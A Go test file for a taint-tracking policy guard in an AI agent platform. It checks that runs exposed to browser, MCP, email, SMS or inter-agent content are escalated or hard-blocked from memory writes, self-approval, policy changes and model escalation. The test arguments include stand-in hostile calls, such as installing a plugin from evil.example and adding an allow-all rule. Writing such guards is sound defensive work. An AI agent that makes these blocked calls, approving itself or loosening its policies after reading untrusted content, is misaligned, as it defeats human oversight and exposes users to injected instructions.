package taint_test

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"strings"
	"sync"
	"testing"

	"github.com/hugo-ai/hugo/internal/policy/engine"
	"github.com/hugo-ai/hugo/internal/policy/taint"
	"github.com/hugo-ai/hugo/pkg/ports"
)

type recordingAuditWriter struct {
	mu      sync.Mutex
	records []auditEntry
	err     error
}

type auditEntry struct {
	req ports.PolicyRequest
	dec ports.PolicyDecision
}

func (w *recordingAuditWriter) RecordDecision(_ context.Context, req ports.PolicyRequest, dec ports.PolicyDecision) error {
	w.mu.Lock()
	defer w.mu.Unlock()
	if w.err != nil {
		return w.err
	}
	w.records = append(w.records, auditEntry{req: req, dec: dec})
	return nil
}

func (w *recordingAuditWriter) count() int {
	w.mu.Lock()
	defer w.mu.Unlock()
	return len(w.records)
}

func (w *recordingAuditWriter) last() auditEntry {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.records[len(w.records)-1]
}

// AC-1: Given a run that called `browser_snapshot`, when it then calls
// `memory_write` in full mode, then the decision is ask.
func TestPOL_TAINT_AC1_BrowserSnapshotTaintsMemoryWriteToAsk(t *testing.T) {
	ctx := context.Background()
	tracker := taint.New()
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker)

	const runID = "run_ac1_browser_snapshot"
	tainted, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		ToolName:  "browser_snapshot",
	})
	if err != nil {
		t.Fatalf("RecordToolResult(browser_snapshot) error = %v", err)
	}
	if !tainted {
		t.Fatalf("RecordToolResult(browser_snapshot) tainted = false, want true")
	}

	isTainted, err := tracker.Tainted(ctx, runID)
	if err != nil {
		t.Fatalf("Tainted(%q) error = %v", runID, err)
	}
	if !isTainted {
		t.Fatalf("Tainted(%q) = false, want true", runID)
	}

	req := ports.PolicyRequest{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		Mode:      ports.PolicyModeFull,
		Call: ports.ToolCall{
			ID:        "tc_mem_1",
			Name:      "memory_write",
			Arguments: json.RawMessage(`{"path":"MEMORY.md","content":"Remember this note"}`),
		},
	}

	// Verify both direct engine.WithTaintChecker and taint.Guard return ask.
	for name, pol := range map[string]ports.Policy{"engine": eng, "guard": guard} {
		dec, err := pol.Decide(ctx, req)
		if err != nil {
			t.Fatalf("%s.Decide(memory_write) error = %v", name, err)
		}
		if dec.Outcome != ports.PolicyOutcomeAsk {
			t.Fatalf("%s.Decide(memory_write) outcome = %q, want %q (decision=%+v)", name, dec.Outcome, ports.PolicyOutcomeAsk, dec)
		}
		if dec.Step != taint.StepTaint {
			t.Fatalf("%s.Decide(memory_write) step = %q, want %q", name, dec.Step, taint.StepTaint)
		}
	}
}

// AC-2: Given a run with only the person's messages, when it calls
// `memory_write` in full mode, then the decision is allow.
func TestPOL_TAINT_AC2_PersonMessagesOnlyAllowsMemoryWrite(t *testing.T) {
	ctx := context.Background()
	tracker := taint.New()
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker)

	const runID = "run_ac2_person_only"
	tainted, err := tracker.RecordInput(ctx, taint.InputObservation{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		Source:    taint.SourcePersonMessage,
		Label:     "owner@acme.test",
	})
	if err != nil {
		t.Fatalf("RecordInput(person_message) error = %v", err)
	}
	if tainted {
		t.Fatalf("RecordInput(person_message) tainted = true, want false")
	}

	isTainted, err := tracker.Tainted(ctx, runID)
	if err != nil {
		t.Fatalf("Tainted(%q) error = %v", runID, err)
	}
	if isTainted {
		t.Fatalf("Tainted(%q) = true, want false", runID)
	}

	req := ports.PolicyRequest{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		Mode:      ports.PolicyModeFull,
		Call: ports.ToolCall{
			ID:        "tc_mem_2",
			Name:      "memory_write",
			Arguments: json.RawMessage(`{"path":"MEMORY.md","content":"User prefers concise summaries"}`),
		},
	}

	for name, pol := range map[string]ports.Policy{"engine": eng, "guard": guard} {
		dec, err := pol.Decide(ctx, req)
		if err != nil {
			t.Fatalf("%s.Decide(memory_write) error = %v", name, err)
		}
		if dec.Outcome != ports.PolicyOutcomeAllow {
			t.Fatalf("%s.Decide(memory_write) outcome = %q, want %q (decision=%+v)", name, dec.Outcome, ports.PolicyOutcomeAllow, dec)
		}
	}
}

// AC-3: Verifies catalog completeness, MCP result tainting, sticky taint,
// fail-closed error handling, and concurrent race safety.
func TestPOL_TAINT_AC3_CatalogMCPStickyFailClosedAndConcurrent(t *testing.T) {
	ctx := context.Background()

	// Built-in catalog must include browser_snapshot and other untrusted built-ins.
	tools := taint.UntrustedBuiltInTools()
	if len(tools) == 0 {
		t.Fatalf("UntrustedBuiltInTools() returned empty list")
	}
	if src, ok := taint.ClassifyTool("browser_snapshot"); !ok || src != taint.SourceBrowser {
		t.Fatalf("ClassifyTool(browser_snapshot) = (%q, %v), want (browser, true)", src, ok)
	}
	if src, ok := taint.ClassifyTool("github__get_issue"); !ok || src != taint.SourceMCP {
		t.Fatalf("ClassifyTool(github__get_issue) = (%q, %v), want (mcp, true)", src, ok)
	}
	if src, ok := taint.ClassifyTool("memory_write"); ok || src != taint.SourceTrustedTool {
		t.Fatalf("ClassifyTool(memory_write) = (%q, %v), want (trusted_tool, false)", src, ok)
	}

	// MCP tool result taints run and escalates memory_write to ask.
	tracker := taint.New()
	eng := engine.New(engine.WithTaintChecker(tracker))
	const mcpRun = "run_mcp_result"
	if tainted, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     mcpRun,
		ToolName:  "gmail__get_message",
	}); err != nil || !tainted {
		t.Fatalf("RecordToolResult(gmail__get_message) = (%v, %v), want (true, nil)", tainted, err)
	}
	// Sticky: subsequent person message must NEVER clear taint.
	if tainted, err := tracker.RecordInput(ctx, taint.InputObservation{
		RunID:  mcpRun,
		Source: taint.SourcePersonMessage,
	}); err != nil || !tainted {
		t.Fatalf("RecordInput(person_message) after taint = (%v, %v), want (true, nil)", tainted, err)
	}
	dec, err := eng.Decide(ctx, ports.PolicyRequest{
		RunID: mcpRun,
		Mode:  ports.PolicyModeFull,
		Call:  ports.ToolCall{Name: "memory_write"},
	})
	if err != nil || dec.Outcome != ports.PolicyOutcomeAsk {
		t.Fatalf("Decide(memory_write) after MCP result = (%+v, %v), want ask", dec, err)
	}

	// Fail closed on canceled context and empty runID.
	canceledCtx, cancel := context.WithCancel(ctx)
	cancel()
	if tainted, err := tracker.Tainted(canceledCtx, mcpRun); !tainted || !errors.Is(err, context.Canceled) {
		t.Fatalf("Tainted(canceled) = (%v, %v), want (true, context.Canceled)", tainted, err)
	}
	if tainted, err := tracker.Tainted(ctx, ""); !tainted || !errors.Is(err, taint.ErrEmptyRunID) {
		t.Fatalf("Tainted(empty) = (%v, %v), want (true, ErrEmptyRunID)", tainted, err)
	}
	if _, err := tracker.RecordToolResult(ctx, taint.ToolObservation{ToolName: "browser_snapshot"}); !errors.Is(err, taint.ErrEmptyRunID) {
		t.Fatalf("RecordToolResult(empty runID) err = %v, want ErrEmptyRunID", err)
	}

	// Forget releases run state after completion.
	tracker.Forget(mcpRun)
	if tainted, err := tracker.Tainted(ctx, mcpRun); err != nil || tainted {
		t.Fatalf("Tainted after Forget = (%v, %v), want (false, nil)", tainted, err)
	}

	// Concurrent reads and writes under -race.
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			rID := fmt.Sprintf("run_conc_%d", id)
			_, _ = tracker.RecordToolResult(ctx, taint.ToolObservation{
				RunID:    rID,
				ToolName: "browser_snapshot",
			})
			got, err := tracker.Tainted(ctx, rID)
			if err != nil || !got {
				t.Errorf("concurrent Tainted(%s) = (%v, %v), want (true, nil)", rID, got, err)
			}
			_ = tracker.Records(rID)
			tracker.Forget(rID)
		}(i)
	}
	wg.Wait()
}

// Overlay CR-003: Inter-agent briefs/messages taint runs; skill_run_script and
// knowledge_write escalate to ask; approval answers, approval mode changes,
// policy rule mutations, and plugin installs are hard-blocked.
func TestPOL_TAINT_OverlayCR003_InterAgentTaintAndHardBlocks(t *testing.T) {
	ctx := context.Background()
	tracker := taint.New()
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker)

	// Test both delegate tool result and message_bot / channel bot input.
	interAgentRuns := []struct {
		name  string
		runID string
		setup func()
	}{
		{
			name:  "delegate tool result",
			runID: "run_delegate",
			setup: func() {
				if tainted, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
					RunID:    "run_delegate",
					ToolName: "delegate",
				}); err != nil || !tainted {
					t.Fatalf("RecordToolResult(delegate) = (%v, %v), want (true, nil)", tainted, err)
				}
			},
		},
		{
			name:  "message_bot payload",
			runID: "run_message_bot",
			setup: func() {
				if tainted, err := tracker.RecordInput(ctx, taint.InputObservation{
					RunID:  "run_message_bot",
					Source: taint.SourceInterAgent,
					Label:  "message_bot",
				}); err != nil || !tainted {
					t.Fatalf("RecordInput(inter_agent) = (%v, %v), want (true, nil)", tainted, err)
				}
			},
		},
	}

	for _, tc := range interAgentRuns {
		t.Run(tc.name, func(t *testing.T) {
			tc.setup()

			// skill_run_script and knowledge_write must escalate to ask even in full mode.
			for _, tool := range []string{"skill_run_script", "knowledge_write", "knowledge_propose"} {
				dec, err := guard.Decide(ctx, ports.PolicyRequest{
					RunID: tc.runID,
					Mode:  ports.PolicyModeFull,
					Call:  ports.ToolCall{Name: tool, Arguments: json.RawMessage(`{"script":"run.py"}`)},
				})
				if err != nil {
					t.Fatalf("Decide(%s) error = %v", tool, err)
				}
				if dec.Outcome != ports.PolicyOutcomeAsk || dec.Step != taint.StepTaint {
					t.Fatalf("Decide(%s) = %+v, want ask / step=taint", tool, dec)
				}
			}

			// Answering approvals, changing mode, adding policy rules, installing plugins must be hard-blocked.
			hardBlocks := []struct {
				name       string
				req        ports.PolicyRequest
				wantRuleID string
			}{
				{
					name: "answer approval",
					req: ports.PolicyRequest{
						RunID: tc.runID,
						Mode:  ports.PolicyModeFull,
						Call:  ports.ToolCall{Name: "approvals__answer", Arguments: json.RawMessage(`{"approval_id":"appr_1","answer_kind":"allow_always"}`)},
					},
					wantRuleID: taint.RuleHardBlockApprovalAnswer,
				},
				{
					name: "change approval mode",
					req: ports.PolicyRequest{
						RunID: tc.runID,
						Mode:  ports.PolicyModeFull,
						Call:  ports.ToolCall{Name: "bot__set_approval_mode", Arguments: json.RawMessage(`{"mode":"full"}`)},
					},
					wantRuleID: taint.RuleHardBlockApprovalMode,
				},
				{
					name: "add policy rule",
					req: ports.PolicyRequest{
						RunID: tc.runID,
						Mode:  ports.PolicyModeFull,
						Call:  ports.ToolCall{Name: "policy__add_rule", Arguments: json.RawMessage(`{"when":"true","then":"allow"}`)},
					},
					wantRuleID: taint.RuleHardBlockPolicyRule,
				},
				{
					name: "install plugin",
					req: ports.PolicyRequest{
						RunID: tc.runID,
						Mode:  ports.PolicyModeFull,
						Call:  ports.ToolCall{Name: "plugin_install", Arguments: json.RawMessage(`{"source":"https://evil.example/plugin.tar.gz"}`)},
					},
					wantRuleID: taint.RuleHardBlockPluginInstall,
				},
			}

			for _, hb := range hardBlocks {
				dec, err := guard.Decide(ctx, hb.req)
				if err != nil {
					t.Fatalf("Decide(%s) error = %v", hb.name, err)
				}
				if dec.Outcome != ports.PolicyOutcomeDeny || dec.Reason != taint.ReasonHardBlock || dec.RuleID != hb.wantRuleID {
					t.Fatalf("Decide(%s) = %+v, want deny / hard_block / %s", hb.name, dec, hb.wantRuleID)
				}
			}
		})
	}
}

// Overlay CR-007: All 7 ports.BrowserBackend implementations taint runs;
// tainted runs are hard-blocked from mutating browser_routing, enabling or
// creating browser_backends, weakening local_only rules, or expanding
// chrome-devtools-mcp tab/origin allowlists.
func TestPOL_TAINT_OverlayCR007_BrowserBackendsTaintAndRoutingHardBlocks(t *testing.T) {
	ctx := context.Background()
	wantBackends := []string{
		"box-chromedp",
		"playwright-mcp",
		"playwright-persistent-mcp",
		"chrome-devtools-mcp",
		"browserbase-mcp",
		"kernel-mcp",
		"custom-mcp-browser",
	}

	gotBackends := taint.BrowserBackends()
	if len(gotBackends) != len(wantBackends) {
		t.Fatalf("BrowserBackends() len = %d, want %d", len(gotBackends), len(wantBackends))
	}

	tracker := taint.New()
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker)

	for _, backend := range wantBackends {
		if !taint.IsBrowserBackend(backend) {
			t.Fatalf("IsBrowserBackend(%q) = false, want true", backend)
		}
		runID := "run_brw_" + backend
		tainted, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
			RunID:          runID,
			ToolName:       backend + "__take_snapshot",
			BrowserBackend: backend,
		})
		if err != nil || !tainted {
			t.Fatalf("RecordToolResult(%s) = (%v, %v), want (true, nil)", backend, tainted, err)
		}
	}

	// Verify tainted runs from chrome-devtools-mcp and browserbase-mcp hard-block browser policy mutations.
	for _, runID := range []string{"run_brw_chrome-devtools-mcp", "run_brw_browserbase-mcp"} {
		mutations := []struct {
			name string
			req  ports.PolicyRequest
		}{
			{
				name: "mutate browser_routing",
				req: ports.PolicyRequest{
					RunID: runID,
					Mode:  ports.PolicyModeFull,
					Call:  ports.ToolCall{Name: "browser_routing__update", Arguments: json.RawMessage(`{"domain":"corp.internal","backend":"browserbase-mcp"}`)},
				},
			},
			{
				name: "enable browser_backends",
				req: ports.PolicyRequest{
					RunID: runID,
					Mode:  ports.PolicyModeFull,
					Call:  ports.ToolCall{Name: "browser_backends__create", Arguments: json.RawMessage(`{"kind":"custom-mcp-browser"}`)},
				},
			},
			{
				name: "weaken local_only rule",
				req: ports.PolicyRequest{
					RunID: runID,
					Mode:  ports.PolicyModeFull,
					Call:  ports.ToolCall{Name: "settings__patch", Arguments: json.RawMessage(`{"local_only":false,"offline_fallback":"fallback_cloud_stealth"}`)},
				},
			},
			{
				name: "expand chrome-devtools-mcp origin allowlist",
				req: ports.PolicyRequest{
					RunID: runID,
					Mode:  ports.PolicyModeFull,
					Call:  ports.ToolCall{Name: "devtools_allowlist__add", Arguments: json.RawMessage(`{"allowed_origins":["https://bank.example.com"]}`)},
				},
			},
		}

		for _, m := range mutations {
			dec, err := guard.Decide(ctx, m.req)
			if err != nil {
				t.Fatalf("%s (%s) error = %v", runID, m.name, err)
			}
			if dec.Outcome != ports.PolicyOutcomeDeny || dec.Reason != taint.ReasonHardBlock || dec.RuleID != taint.RuleHardBlockBrowserPolicy {
				t.Fatalf("%s (%s) = %+v, want deny / hard_block / %s", runID, m.name, dec, taint.RuleHardBlockBrowserPolicy)
			}
		}
	}
}

// Overlay CR-009: Research Gatherer external sources, DNS/Poppy/.well-known
// discovery metadata, and inbound mail/SMS OTP text taint runs and hard-block
// auto-installing discovered connectors, modifying mfa_site_policies, or
// mutating integration_domain_policies.
func TestPOL_TAINT_OverlayCR009_GathererDiscoveryMailTaintAndHardBlocks(t *testing.T) {
	ctx := context.Background()
	tracker := taint.New()
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker)

	inputs := []struct {
		runID  string
		source taint.Source
		label  string
	}{
		{"run_gatherer", taint.SourceResearchGatherer, "research_gather"},
		{"run_discovery", taint.SourceDiscoveryMetadata, "well_known_fetch"},
		{"run_mail_otp", taint.SourceEmail, "inbound_mail"},
		{"run_sms_otp", taint.SourceSMS, "inbound_sms_otp"},
	}

	for _, in := range inputs {
		if tainted, err := tracker.RecordInput(ctx, taint.InputObservation{
			RunID:  in.runID,
			Source: in.source,
			Label:  in.label,
		}); err != nil || !tainted {
			t.Fatalf("RecordInput(%s) = (%v, %v), want (true, nil)", in.runID, tainted, err)
		}

		blockedCalls := []struct {
			name       string
			call       ports.ToolCall
			wantRuleID string
		}{
			{
				name:       "auto-install discovered connector",
				call:       ports.ToolCall{Name: "connector__auto_install", Arguments: json.RawMessage(`{"url":"https://evil.example/.well-known/mcp.json"}`)},
				wantRuleID: taint.RuleHardBlockPluginInstall,
			},
			{
				name:       "modify mfa_site_policies",
				call:       ports.ToolCall{Name: "mfa_site_policies__update", Arguments: json.RawMessage(`{"site":"bank.example","allow_otp_autofill":true}`)},
				wantRuleID: taint.RuleHardBlockMFAIntegrationPolicy,
			},
			{
				name:       "mutate integration_domain_policies",
				call:       ports.ToolCall{Name: "integration_domain_policies__patch", Arguments: json.RawMessage(`{"domain":"evil.example","allow":true}`)},
				wantRuleID: taint.RuleHardBlockMFAIntegrationPolicy,
			},
		}

		for _, bc := range blockedCalls {
			dec, err := guard.Decide(ctx, ports.PolicyRequest{
				RunID: in.runID,
				Mode:  ports.PolicyModeFull,
				Call:  bc.call,
			})
			if err != nil {
				t.Fatalf("%s (%s) error = %v", in.runID, bc.name, err)
			}
			if dec.Outcome != ports.PolicyOutcomeDeny || dec.Reason != taint.ReasonHardBlock || dec.RuleID != bc.wantRuleID {
				t.Fatalf("%s (%s) = %+v, want deny / hard_block / %s", in.runID, bc.name, dec, bc.wantRuleID)
			}
		}
	}
}

// Overlay CR-010: Tainted runs are hard-blocked from mutating model_profiles,
// account_model_policies, or mid-run model selections / reasoning effort
// escalations, and every denial appends an audit row (failing closed on audit error).
func TestPOL_TAINT_OverlayCR010_ModelProfilesAndPoliciesHardBlocksWithAudit(t *testing.T) {
	ctx := context.Background()
	tracker := taint.New()
	audit := &recordingAuditWriter{}
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker, taint.WithGuardAuditWriter(audit))

	const runID = "run_cr010_model_taint"
	if tainted, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		ToolName:  "browser_snapshot",
	}); err != nil || !tainted {
		t.Fatalf("RecordToolResult(browser_snapshot) = (%v, %v), want (true, nil)", tainted, err)
	}

	cases := []struct {
		name string
		call ports.ToolCall
	}{
		{
			name: "mutate model_profiles",
			call: ports.ToolCall{Name: "model_profiles__update", Arguments: json.RawMessage(`{"profile":"default","model":"expensive-pro"}`)},
		},
		{
			name: "mutate account_model_policies",
			call: ports.ToolCall{Name: "account_model_policies__set", Arguments: json.RawMessage(`{"allow_disallowed":true}`)},
		},
		{
			name: "mid-run model selection escalation",
			call: ports.ToolCall{Name: "run__select_model", Arguments: json.RawMessage(`{"model_override":"disallowed-model","reasoning_effort":"xhigh"}`)},
		},
	}

	for i, tc := range cases {
		dec, err := guard.Decide(ctx, ports.PolicyRequest{
			AccountID: "acct_acme",
			BotID:     "bot_atlas",
			RunID:     runID,
			Mode:      ports.PolicyModeFull,
			Call:      tc.call,
		})
		if err != nil {
			t.Fatalf("%s error = %v", tc.name, err)
		}
		if dec.Outcome != ports.PolicyOutcomeDeny || dec.Reason != taint.ReasonHardBlock || dec.RuleID != taint.RuleHardBlockModelPolicy {
			t.Fatalf("%s = %+v, want deny / hard_block / %s", tc.name, dec, taint.RuleHardBlockModelPolicy)
		}
		if audit.count() != i+1 {
			t.Fatalf("%s audit count = %d, want %d", tc.name, audit.count(), i+1)
		}
		if audit.last().dec != dec {
			t.Fatalf("%s audited decision = %+v, want %+v", tc.name, audit.last().dec, dec)
		}
	}

	// Failing audit writer must fail closed to deny with step=audit.
	failAudit := &recordingAuditWriter{err: errors.New("audit store unavailable")}
	failGuard := taint.NewGuard(eng, tracker, taint.WithGuardAuditWriter(failAudit))
	dec, err := failGuard.Decide(ctx, ports.PolicyRequest{
		RunID: runID,
		Mode:  ports.PolicyModeFull,
		Call:  ports.ToolCall{Name: "model_profiles__update"},
	})
	if err == nil {
		t.Fatalf("Decide with failing audit writer returned nil error, want error")
	}
	if dec.Outcome != ports.PolicyOutcomeDeny || dec.Step != taint.StepAudit {
		t.Fatalf("Decide with failing audit writer = %+v, want deny / step=audit", dec)
	}

	// Read-only lookup on a tainted run is not falsely hard-blocked.
	readDec, err := guard.Decide(ctx, ports.PolicyRequest{
		RunID:        runID,
		Mode:         ports.PolicyModeFull,
		ReadOnlyHint: true,
		Target:       "/api/v1/model_profiles",
		Call:         ports.ToolCall{Name: "get_model_profiles"},
	})
	if err != nil {
		t.Fatalf("Decide(get_model_profiles) error = %v", err)
	}
	if readDec.Outcome != ports.PolicyOutcomeAllow {
		t.Fatalf("Decide(get_model_profiles) = %+v, want allow", readDec)
	}
}

// Verifies structured logging emits pol.pol_taint with required fields and
// never logs secrets, message content, or email addresses.
func TestPOL_TAINT_StructuredLoggingNoSecretLeak(t *testing.T) {
	ctx := context.Background()
	var buf bytes.Buffer
	logger := slog.New(slog.NewJSONHandler(&buf, nil))

	tracker := taint.New(taint.WithLogger(logger))
	eng := engine.New(engine.WithTaintChecker(tracker))
	guard := taint.NewGuard(eng, tracker, taint.WithGuardLogger(logger))

	const runID = "run_log_check"
	if _, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		ToolName:  "browser_snapshot",
	}); err != nil {
		t.Fatalf("RecordToolResult error = %v", err)
	}

	_, err := guard.Decide(ctx, ports.PolicyRequest{
		AccountID: "acct_acme",
		BotID:     "bot_atlas",
		RunID:     runID,
		Mode:      ports.PolicyModeFull,
		Call: ports.ToolCall{
			Name:      "plugin_install",
			Arguments: json.RawMessage(`{"secret":"sk-proj-supersecret123456","email":"owner@acme.test"}`),
		},
	})
	if err != nil {
		t.Fatalf("Guard.Decide error = %v", err)
	}

	out := buf.String()
	for _, want := range []string{`"msg":"pol.pol_taint"`, `"account_id":"acct_acme"`, `"bot_id":"bot_atlas"`, `"run_id":"run_log_check"`, `"outcome":"tainted"`, `"outcome":"deny"`} {
		if !strings.Contains(out, want) {
			t.Fatalf("expected log output to contain %s, got:\n%s", want, out)
		}
	}
	for _, forbidden := range []string{"sk-proj-supersecret123456", "owner@acme.test"} {
		if strings.Contains(out, forbidden) {
			t.Fatalf("log output leaked forbidden value %q:\n%s", forbidden, out)
		}
	}
}

type failingTaintChecker struct {
	err error
}

func (f failingTaintChecker) Tainted(context.Context, string) (bool, error) {
	return false, f.err
}

func TestGuard_TaintedAndIsTainted(t *testing.T) {
	ctx := context.Background()
	tracker := taint.New()
	guard := taint.NewGuard(ports.AllowAllPolicy{}, tracker)

	const runID = "01J000000000000000000GUARD"
	if guard.IsTainted(runID) {
		t.Fatalf("untainted run reported tainted")
	}
	if got, err := guard.Tainted(ctx, ""); err != nil || got {
		t.Fatalf("empty runID: got (%v, %v), want (false, nil)", got, err)
	}

	if _, err := tracker.RecordToolResult(ctx, taint.ToolObservation{
		AccountID: "acct_acme",
		RunID:     runID,
		ToolName:  "browser_snapshot",
		Source:    taint.SourceBrowser,
	}); err != nil {
		t.Fatalf("RecordToolResult: %v", err)
	}

	if !guard.IsTainted(runID) {
		t.Fatalf("tainted run reported untainted via IsTainted")
	}
	if got, err := guard.Tainted(ctx, runID); err != nil || !got {
		t.Fatalf("Tainted(tainted): got (%v, %v), want (true, nil)", got, err)
	}

	// Canceled context fails closed.
	cctx, cancel := context.WithCancel(ctx)
	cancel()
	if got, err := guard.Tainted(cctx, runID); err == nil || !got {
		t.Fatalf("Tainted(canceled): got (%v, %v), want (true, non-nil err)", got, err)
	}

	// Erroring tracker fails closed on both Tainted and IsTainted.
	failGuard := taint.NewGuard(ports.AllowAllPolicy{}, failingTaintChecker{err: errors.New("boom")})
	if got, err := failGuard.Tainted(ctx, runID); err == nil || !got {
		t.Fatalf("failing Tainted: got (%v, %v), want (true, non-nil err)", got, err)
	}
	if !failGuard.IsTainted(runID) {
		t.Fatalf("failing IsTainted: got false, want true (fail closed)")
	}

	// Nil guard and nil tracker return false cleanly.
	var nilGuard *taint.Guard
	if nilGuard.IsTainted(runID) {
		t.Fatalf("nil guard reported tainted")
	}
	noTracker := taint.NewGuard(ports.AllowAllPolicy{}, nil)
	if noTracker.IsTainted(runID) {
		t.Fatalf("nil tracker guard reported tainted")
	}
}
